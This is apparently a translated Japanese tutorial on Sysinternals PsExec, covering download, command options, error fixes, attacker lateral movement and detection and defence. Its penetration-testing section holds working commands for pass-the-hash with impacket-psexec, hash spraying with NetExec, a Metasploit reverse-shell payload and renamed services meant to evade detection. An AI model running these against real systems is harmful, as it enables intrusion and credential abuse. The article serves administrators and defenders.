---
title: PsExecの使い方・ダウンロード・エラーの対処法
description: PsExecの使い方を解説。ダウンロード、主なコマンドとオプション、PowerShellでの実行、Access is deniedの対処、横展開に使われる手口と防御まで紹介します。
image: /psexec-windows-download-comandi-lateral-movement.webp
draft: false
date: 2027-01-01
categories:
  - windows
subcategories:
  - active-directory
tags:
  - PsExec
  - Sysinternals
  - Windows
  - Active Directory
  - Lateral Movement
slug: psexec
keyword: psexec
ai_label: translated
---
**PsExecは、ネットワーク越しに別のWindowsコンピューターでコマンドを実行するMicrosoftのツールです。** ここでは、公式のダウンロード先、すぐに使えるコマンド、よくあるエラーの解決法を紹介します。そのあとで攻撃側の視点から、Kaliやハッシュだけを使った横展開での使い方、残る痕跡、そしてそれを止める方法を説明します。

## PsExecとは何ですか？

PsExecは、Microsoftが提供するSysinternalsツール群のPsToolsに含まれています。コンピューター名とコマンドを指定すると、そのコンピューターでコマンドを実行し、結果を返します。実行先のコンピューターに事前に何かをインストールする必要はありません。

管理者は、多くのマシンへの点検や、離れたPCの修復にPsExecを使います。攻撃者も同じ理由で使います。有効なパスワードがあれば、あるコンピューターから次のコンピューターへ移れるからです。MITREはこれをS0029として分類し、Volt Typhoon、Turla、Akiraといったグループに関連付けています。

## PsExecのダウンロードとインストール

ダウンロードは[公式のMicrosoftのページ](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)からだけにしてください。ほかの場所から入手した`psexec.exe`は改ざんされている可能性があります。PowerShellなら次のようにします:

```powershell
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/PSTools.zip" -OutFile PSTools.zip
Expand-Archive PSTools.zip -DestinationPath C:\Tools\PSTools\

# Microsoftの署名を確認
Get-AuthenticodeSignature C:\Tools\PSTools\PsExec64.exe | Format-List Status, SignerCertificate
```

インストーラーはありません。`PATH`内のフォルダーにコピーして実行するだけです。アーカイブには`PsExec.exe`と`PsExec64.exe`が入っています。64ビット版のシステムでは後者を使います。初回はライセンスへの同意が必要です。同意しないと、スクリプトがウィンドウを待ち続けて止まってしまいます:

```cmd
copy C:\Tools\PSTools\PsExec.exe C:\Windows\System32\
psexec -accepteula
```

Windows 8.1とWindows Server 2012以降で動作します。ウイルス対策ソフトが「remote admin」として検出しても、感染しているわけではありません。Microsoftによると、ツール自体に問題はないものの、ウイルスに悪用されたことがあるそうです。

## PsExecの仕組み

PsExecは、Windowsに最初から備わっている仕組みを組み合わせて動きます。ファイル共有（**SMB**、ポート445）と、バックグラウンドで動くプログラムであるサービスです。

![PsExecでコマンドを実行したときの動作](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQxOCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDvjgYLjgarjgZ/jga5QQyB8IOODquODouODvOODiOOBruOCs+ODs+ODlOODpeODvOOCv+ODvCZxdW90OywgJnF1b3Q7ISAxICZndDsgMiB8IOeuoeeQhuWFseacieOBq+aOpee2miZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBQU0VYRVNWQy5leGXjgpLjgrPjg5Tjg7wmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgUFNFWEVTVkPjgrXjg7zjg5PjgrnjgpLkvZzmiJDjgZfjgabotbfli5UmcXVvdDssICZxdW90OzIgJmd0OyAxIHwg44Kz44Oe44Oz44OJ44Gu57WQ5p6c44KS6L+U44GZJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjQxOCIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMDAiIHgyPSIxNDYiIHkyPSI0MDYiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDE0IiB5MT0iMTAwIiB4Mj0iNDE0IiB5Mj0iNDA2IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMTg5LjQxOSIgeT0iMTE0IiB3aWR0aD0iMTgxLjE2MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjEzNiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+MS4g566h55CG5YWx5pyJ44Gr5o6l57aaPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxNjMiIHgyPSI0MTAiIHkyPSIxNjMiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjE0My43NzMiIHk9IjE4NyIgd2lkdGg9IjI3Mi40NTQiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyMDkiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIFBTRVhFU1ZDLmV4ZeOCkuOCs+ODlOODvDwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMjM2IiB4Mj0iNDEwIiB5Mj0iMjM2IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI5NS40MzA0IiB5PSIyNjAiIHdpZHRoPSIzNjkuMTM5IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjgyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBQU0VYRVNWQ+OCteODvOODk+OCueOCkuS9nOaIkOOBl+OBpui1t+WLlTwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMzA5IiB4Mj0iNDEwIiB5Mj0iMzA5IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNjAuNTI5IiB5PSIzMzMiIHdpZHRoPSIyMzguOTQyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzU1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiDjgrPjg57jg7Pjg4njga7ntZDmnpzjgpLov5TjgZk8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjM4MiIgeDI9IjE1MCIgeTI9IjM4MiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxNDYiIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj7jgYLjgarjgZ/jga5QQzwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPuODquODouODvOODiOOBruOCs+ODs+ODlOODpeODvDwvdGV4dD4KICA8dGV4dCB4PSI0MTQiIHk9IjgxLjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPuOCv+ODvDwvdGV4dD4KPC9zdmc+Cg==)

結果は**名前付きパイプ**を通って戻ります。これは2つのプログラムが通信に使う、名前の付いた通り道です。最後にサービスは削除されます。PsExecを有効にするスイッチはありません。リモートのコンピューターには次の3つが必要です。

- **ポート445が開いていること**（リモートのコンピューター側）。
- **そのコンピューターの管理者アカウント**。ドメイン管理者である必要はありません。
- **`ADMIN$`共有**に接続でき、書き込めること。これは`C:\Windows`フォルダーをネットワーク越しに見たもので、Windowsが自動的に作成します。

これらをまとめて確認するには、共有への接続を試します。アスタリスクを付けると、パスワードの入力を求められ、コマンドラインに残りません:

```cmd
net use \\192.168.10.50\ADMIN$ /user:CORP\administrator *
```

プロトコルの詳細はSMBとポート445のガイドにあります。

## PsExecの使い方とオプション：構文と例

PsExecのコマンドは、コンピューター名、オプション、最後に実行するコマンドの順に書きます:

```cmd
psexec \\computer [options] command [arguments]
```

| オプション | 内容 |
| --- | --- |
| `-u` と `-p` | ユーザー名とパスワード。`-p`がないと、パスワードの入力を求められ、画面には表示されません |
| `-s` | SYSTEMとして実行します。そのマシンで最も強力なアカウントです |
| `-h` | アカウントが持っている場合、完全な管理者権限で実行します |
| `-i` | 指定したセッションのデスクトップにプログラムを表示します |
| `-c` | 先に自分のプログラムをリモートのコンピューターにコピーします |
| `-d` | プログラムの終了を待ちません |
| `-l` | 制限付きユーザーの権限で実行します |
| `-w` | リモートのコンピューターでの作業フォルダーです |
| `-n` | 接続を待つ秒数です |
| `-r` | サービスの名前を変更します |
| `-accepteula`、`-nobanner` | ライセンスのウィンドウとヘッダーを表示しません |

`-p`は、できるだけ使わないでください。ネットワーク上ではパスワードは暗号化されて流れますが、自分のPCではコマンドラインに残り、Windowsのログに保存される場合があります。

### リモートでコマンドプロンプトを開く

これがもっとも一般的な使い方です。相手のコンピューターで動く`cmd`のウィンドウを開きます。

```cmd
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd.exe
```

`hostname`と入力すると今どのコンピューターにいるか確認でき、`exit`で終了します。コマンドを1つだけ実行するなら、末尾に書きます:

```cmd
:: ネットワーク設定
PsExec.exe \\192.168.10.50 -u CORP\administrator ipconfig /all

:: 接続中のユーザー
PsExec.exe \\192.168.10.50 -u CORP\administrator query user

:: パイプを使うときは cmd /c が必要
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c "dir C:\Users | findstr /i admin"
```

`-u`を付けないと、コマンドは自分のアカウントで実行されますが、そこからネットワーク上の別のリソースにはアクセスできません。共有フォルダーを読む必要がある場合は、`-u`でユーザーを指定してください。

### SYSTEM権限またはAdministrator権限でPsExecを実行

`-s`を付けると、コマンドは**SYSTEM**として実行されます。管理者でも触れない領域が必要なときに使います。たとえばSAMやSECURITYのレジストリキーです。コンピューターを指定しなければ、自分のPCでも動作します:

```cmd
:: リモートのコンピューターでSYSTEMとしてプロンプトを開く
PsExec.exe \\192.168.10.50 -u CORP\administrator -s cmd.exe

:: 自分のPCでSYSTEMとしてレジストリを開く
psexec -i -d -s c:\windows\regedit.exe
```

```text
C:\Windows\system32> whoami
nt authority\system
```

自分のアカウントの完全な権限を、SYSTEMにならずに使いたい場合は`-h`を使います。2つ目の例では、「管理者として実行」でプロンプトを開いてください。

### PowerShellからPsExecを使う

PowerShellもほかのプログラムと同じなので、`cmd.exe`の代わりに指定できます。スクリプトの場合は、先にリモートのコンピューターへコピーし、フルパスを指定してください。`-c`は実行可能ファイルしかコピーしないためです:

```cmd
:: コマンドを1つだけ実行
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -Command "Get-Process | Select-Object -First 5"

:: スクリプトを実行
copy C:\Tools\inventory.ps1 \\192.168.10.50\C$\Windows\Temp\inventory.ps1
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\inventory.ps1
```

### プログラム、バッチファイル、MSIの実行

```cmd
:: 自分のPCからプログラムをコピーして実行
PsExec.exe \\192.168.10.50 -u CORP\administrator -c C:\Tools\agent.exe

:: そこにすでにあるバッチファイル
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c C:\Scripts\cleanup.bat

:: MSIパッケージを、ウィンドウも再起動もなしで
copy C:\Installers\7z2501-x64.msi \\192.168.10.50\C$\Windows\Temp\7z2501-x64.msi
PsExec.exe \\192.168.10.50 -u CORP\administrator msiexec /i C:\Windows\Temp\7z2501-x64.msi /qn /norestart
```

コマンドの後ろにあるパスは、常にリモートのコンピューターのパスです。

### 複数のコンピューターに同時に実行

1行に1つずつコンピューター名を書いたテキストファイルを作り、@を付けて指定します:

```cmd
PsExec.exe @targets.txt -u CORP\administrator hostname
```

`\\*`を使うと、ドメインのすべてのコンピューターでコマンドが始まります。まずは1台だけで試してください。そこでミスをすると、全台に広がるからです。

### サービスの有効化とPCの再起動

管理者がPsExecをよく使うのは次のような作業で、たいていはほかのアクセス方法がまだ有効になっていないときです:

```cmd
:: PowerShell Remotingを有効にする
PsExec.exe \\192.168.10.50 -u CORP\administrator -s powershell.exe -NoProfile -Command "Enable-PSRemoting -Force"

:: リモートデスクトップを有効にする
PsExec.exe \\192.168.10.50 -u CORP\administrator -s reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f

:: グループポリシーを更新する
PsExec.exe \\192.168.10.50 -u CORP\administrator gpupdate /force

:: 1分後に再起動（PsExecは不要）
shutdown /r /m \\192.168.10.50 /t 60
```

[リモートデスクトップ](/ja/articles/remote-desktop-rdp-port-3389/)を有効にする場合は、対応するファイアウォールのルールも有効にしてください。攻撃者も同じコマンドで2つ目の入口を作ります。ログにこれらのコマンドが見つかったら、誰が実行したのか確認してください。

## PsExecでアクセスが拒否されたときの対処法

まず次の3つを順に確認してください。**Access is denied**（アクセスが拒否されました）の原因として多いのは、次のいずれかです:

1. **アカウントが、そのコンピューターの管理者ではない。** 上で説明した`net use`で確認できます。
2. **ローカルアカウントで、Windowsがネットワーク経由の権限を取り除いている。** これはUACの保護です。ローカルアカウントにだけ適用され、ドメインアカウントには適用されません。望ましい解決方法は、そのPCの管理者であるドメインアカウントを使うことです。
3. **ウイルス対策ソフトが**ファイルのコピーやサービスの作成を**ブロックしている。** リモートのコンピューターで警告を確認してください。

リモートのコンピューターでUACの保護が有効かどうかは、次で確認できます:

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
```

値が存在しないか0なら、保護は有効です。1なら無効です。ラボでは問題ありませんが、企業では使わないでください。ローカルアカウントが盗まれた場合に、攻撃の道を開いてしまうからです。

| メッセージ | 確認すること |
| --- | --- |
| 'psexec'は内部コマンドまたは外部コマンドとして認識されていません | プロンプトがファイルを見つけられていません。展開したフォルダーに移動するか、`C:\Windows\System32`にコピーしてください |
| `The network path was not found` | コンピューターの電源が切れている、名前が間違っている、またはポート445が閉じている可能性があります。IPアドレスで試してください |
| `Couldn't install PSEXESVC service` | 権限、ウイルス対策ソフト、または`ADMIN$`共有が無効になっていないか確認してください |
| `The specified service already exists` | 前回のサービスが残っています。`sc delete PSEXESVC`で削除してください |
| `The handle is invalid` | `-h`または`-i`で再試行してください |

## ペネトレーションテストでのPsExec：横展開

横展開とは、侵害したコンピューターから、ほかのコンピューターへ移ることです。管理者のパスワードかハッシュがあれば、PsExecで数秒のうちにSYSTEMのシェルが得られます。以下のコマンドは、ラボ、CTF、書面で許可されたテストのためのものです。

認証情報は通常、認証情報のダンプ、Kerberoasting、または使い回しのパスワードから得られます。手当たり次第に実行する前に、BloodHoundでどのマシンが目標に近いかを確認してください。どの試行も痕跡を残すからです。

### KaliからのImpacket-psexec

Linuxでは、Impacketの`psexec.py`を使います。Kaliでは`impacket-psexec`という名前です。同じ処理を別のサービスで行い、パスワードの代わりにハッシュやチケットも受け付けます:

```bash
# パスワードが求められる
impacket-psexec CORP/administrator@192.168.10.50

# NTハッシュを使う（pass the hash）
impacket-psexec -hashes :<NTHASH> CORP/administrator@192.168.10.50

# すでに持っているKerberosチケットを使う
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass CORP.LOCAL/administrator@fileserver01.corp.local

# シェルを開かずにコマンドを1つだけ実行
impacket-psexec CORP/administrator@192.168.10.50 "ipconfig /all"
```

```text
[*] Requesting shares on 192.168.10.50.....
[*] Found writable share ADMIN$
[*] Uploading file hKpLm9xQ.exe
[*] Opening SVCManager on 192.168.10.50.....
[*] Creating service aBcD on 192.168.10.50.....
[*] Starting service aBcD.....
[!] Press help for extra shell commands

C:\Windows\system32> whoami
nt authority\system
```

pass the hashが可能なのは、WindowsがNTLM認証でパスワードではなくハッシュを使うからです。Kerberosを使う場合は、IPアドレスではなくコンピューター名を使います。シェルの中では、`lget`でファイルをダウンロードし、`lput`でアップロードします。文字化けする場合は、`-codec ibm850`を追加してください。日本語版Windowsでは、ibm850の代わりにcp932と書きます。

### 認証情報が有効な場所を探す

NetExecは、1つのアカウントをネットワーク全体で試します。`Pwn3d!`と表示された場所では管理者権限があるので、PsExecが使えます:

```bash
nxc smb 192.168.10.0/24 -u administrator -H <NTHASH>

# コマンドを実行する
nxc smb 192.168.10.50 -u administrator -H <NTHASH> -x "whoami" --exec-method smbexec
```

アカウントロックアウトのポリシーは先に確認してください。間違ったハッシュを何度も試すと、本物のユーザーをロックしてしまうことがあります。

### Metasploitを使ったPsExec

Metasploitのモジュールも同じ作業を行い、Meterpreterのセッションを残します。`SMBPass`にはパスワード、またはハッシュのペアを入力できます:

```text
msf > use exploit/windows/smb/psexec
set RHOSTS 192.168.10.50
set SMBDomain CORP
set SMBUser administrator
set SMBPass <LMHASH>:<NTHASH>
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.10.5
run
```

プログラムを対象にアップロードするので、ウイルス対策ソフトに止められやすくなります。

### PsExecを使わずに同じことをする

PsExecは、Windowsに標準で備わっている`sc.exe`でできることを自動化しているだけです。ツールを持ち込めない場合は、自分でサービスを作成します:

```cmd
:: サービスを作成し、起動し、結果を読む
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\Windows\Temp\o.txt" start= demand
sc.exe \\TARGET start HTSvc
type \\TARGET\C$\Windows\Temp\o.txt

:: 後始末
sc.exe \\TARGET delete HTSvc
del \\TARGET\C$\Windows\Temp\o.txt
```

起動はタイムアウトのエラーで終わります。`cmd.exe`は本当のサービスではないためです。ただしコマンドは実行済みです。マシンがインターネットに出られる場合は、ダウンロードせずにPsExecを実行することもできます:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

### サービス名を変えたときに残る痕跡

承認されたテストでは、防御側が`PSEXESVC`という名前だけを探しているかどうかを確認できます:

```cmd
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

```bash
impacket-psexec CORP/administrator@192.168.10.50 -service-name HTSvc -remote-binary-name svcvol.exe
```

名前は変わりますが、それ以外は変わりません。Windowsにはやはり新しいサービスが登録されます。Impacket 0.13.1のコードでは、パイプの名前も同じままです。メインのパイプは`RemCom_communicaton`という名前で、通常のプログラムにはない綴りの誤りがあります。

## PsExecの代替手段

| ツール | ポート | ファイルのコピー | サービスの作成 | 選ぶ場面 |
| --- | --- | --- | --- | --- |
| PsExec | 445 | はい | はい | Windowsで、すぐにSYSTEM権限が必要なとき |
| impacket-psexec | 445 | はい | はい | Linuxにいる場合、またはハッシュしかない場合 |
| smbexec | 445 | いいえ | はい、コマンドごとに | アップロードしたプログラムがブロックされる場合 |
| wmiexec | 135と445 | いいえ | いいえ | サービスを避けたいとき |
| dcomexec | 135と445 | いいえ | いいえ | WMIがブロックされている場合 |
| Evil-WinRM | 5985 | いいえ | いいえ | WinRMが有効でPowerShellを使いたい場合 |

日常のPC管理には、PowerShell Remotingが一番よい選択です。ファイルのコピーもサービスの作成も不要です。PsExecは、WinRMが無効な場合やSYSTEM権限が必要な場合に便利です。

## PSEXESVC.exeとログでのPsExecの見分け方

`PSEXESVC.exe`は、リモートのコンピューターで`C:\Windows`から実行されるPsExecの構成要素です。これが見つかったのに、PsExecを使う管理者がいない場合は、説明がつくまで侵入として扱ってください。

| イベント | ログ | 分かること |
| --- | --- | --- |
| 7045 | System | サービスがインストールされた。名前、ファイル、アカウント |
| 4697 | Security | 同じ内容。「セキュリティ システムの拡張」の監査が有効な場合 |
| 4624 タイプ3 | Security | ネットワーク経由のログオン。誰がどこから |
| 4672 | Security | そのログオンが管理者権限を持っていた |
| 5145 | Security | `ADMIN$`で開かれた、または書き込まれたファイル |
| Sysmon 11 | Sysmon | `C:\Windows`に作成されたファイル |
| Sysmon 17と18 | Sysmon | パイプが作成された、または使用された |

7045から確認してください。設定は不要です。有名な名前のものだけでなく、新しいサービスをすべて探します:

```powershell
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} |
    Select-Object TimeCreated, Message
```

次に手がかりを組み合わせます。タイプ3のログオン、`C:\Windows`の新しいファイル、同じ1分間に作られた新しいサービスがあれば、それはPsExecか、それに似たものです。名前が何であっても同じです。タイプ3の意味はログオンの種類のガイドにあります。

### 見落とされやすい痕跡

公式のプログラムを、実行せずに開いて何を書き込むかを確認しました。サービスのほかに、キーファイルも使います:

- **`PSEXEC-<HOST>-<8 digits>.key`** が`C:\Windows`にあります。名前は常に同じパターンなので、サービス名が違っていても手がかりになります。
- **`\pipe\PSEXESVC`**、PsExecのパイプです。Impacketの場合は`RemCom_`を探してください。
- 攻撃元のコンピューターの **`EulaAccepted`** のレジストリ値。そこで誰かがPsExecを使ったことを示します。

```powershell
# 攻撃された側のコンピューター
Get-ChildItem C:\Windows\PSEXEC-*.key

# 攻撃元のコンピューター、疑わしいユーザーで
reg query HKCU\Software\Sysinternals\PsExec /v EulaAccepted
```

### 残ったサービスの削除

接続が切れると、サービスが残ることがあります。攻撃を疑う場合は、先にファイルとログを保存し、それから次を実行します:

```cmd
sc query PSEXESVC
sc stop PSEXESVC
sc delete PSEXESVC
del C:\Windows\PSEXESVC.exe
```

## PsExecからの防御策

PsExecは脆弱性を突くのではなく、有効な認証情報を使います。ツールを取り除いても効果は小さく、盗まれたパスワードを役に立たなくすることが重要です。重要度の順に:

1. **ローカル管理者のパスワードを端末ごとに変える**。[Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)が自動で変更します。これにより、盗まれたハッシュは1台のPCでしか使えません。
2. **ユーザーのPC同士のポート445を閉じる。** 2台の端末が直接通信する必要はほとんどなく、Windowsのファイアウォールで十分です。
3. **`LocalAccountTokenFilterPolicy`を0にするか、設定しない**（Windowsの初期状態のとおりです）。
4. **PsExecやWMIで作られたプロセスをブロックするDefenderのルール。** まず監査モードだけで有効にしてください。
5. **ドメイン管理者アカウントは、必要なサーバーでのみ使う。** 一般のPCのログオンには使わないでください。

Defenderのルールは、管理者としてPowerShellで次のように有効にします:

```powershell
# 最初は記録のみ：何がブロックされるかを確認
Add-MpPreference -AttackSurfaceReductionRules_Ids d1e49aac-8f56-4280-b9ba-993a6d77406c -AttackSurfaceReductionRules_Actions AuditMode
```

正当な利用が見られなくなったら、`AuditMode`から`Enabled`へ切り替えてください。Microsoft Configuration Managerでクライアントを管理している場合は使わないでください。そのクライアントはWMIに依存しているからです。

## PsExecに関するよくある質問

### PsExecはウイルスですか？安全ですか？

Microsoftの署名があるツールなので、公式サイトからダウンロードすれば安全です。多くの攻撃者が使うため、ウイルス対策ソフトが検出することがあります。

### PsExecで別のユーザーを指定するには？

`-u DOMAIN\user`を使います。パスワードの入力を求められます。管理者として完全な権限が必要な場合は、`-h`を追加してください。

### PsExecでパスワードの代わりにハッシュを使えますか？

Sysinternals版にはハッシュのオプションはありません。`impacket-psexec`なら、`-hashes`を使って可能です。

### PsExecはWindows 11に含まれていますか？

含まれていません。別途ダウンロードが必要です。使い方は以前のバージョンと同じです。

### PsExecは痕跡を残しますか？

残します。少なくともイベント7045とネットワーク経由のログオンが記録されます。サービス名を変えても、それらは消えません。

## 出典

- [PsExec - Sysinternals - Microsoft Learn](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
- [PsExec, Software S0029 - MITRE ATT&CK](https://attack.mitre.org/software/S0029/)
- [Attack surface reduction rules reference - Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
